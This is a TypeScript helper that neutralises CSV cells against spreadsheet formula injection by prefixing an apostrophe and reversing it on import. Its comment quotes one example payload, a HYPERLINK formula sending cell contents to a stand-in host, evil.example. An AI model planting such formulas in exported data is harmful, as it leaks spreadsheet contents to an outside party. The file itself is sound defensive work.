// CSV cells for files people open in Excel, LibreOffice or Google Sheets.
//
// Formula injection (CWE-1236): a spreadsheet runs a cell that starts with = + - @
// (and tab / carriage return, which some apps skip before reading one of those).
// A task named `=HYPERLINK("https://evil.example?"&A1,"Open")` written by a member, an
// AI agent or an import would run when the owner opens the report. A leading `'`
// makes the spreadsheet show the text as is. OWASP "CSV Injection" recommends this.
//
// The prefix is reversible: a value that already starts with apostrophes followed by
// a trigger gets one more, and the import removes exactly one, so an export/import
// round trip keeps every name unchanged.

const NEEDS_PREFIX = /^'*[=+\-@\t\r]/;

/** One CSV cell: neutralised against formulas, quoted when needed. */
export function csvCell(value: string): string {
  const safe = NEEDS_PREFIX.test(value) ? `'${value}` : value;
  return /[",\r\n]/.test(safe) ? `"${safe.replace(/"/g, '""')}"` : safe;
}

/** Reverses csvCell's prefix on a parsed cell (used by the CSV import). */
export function fromCsvCell(value: string): string {
  return /^'+[=+\-@\t\r]/.test(value) ? value.slice(1) : value;
}
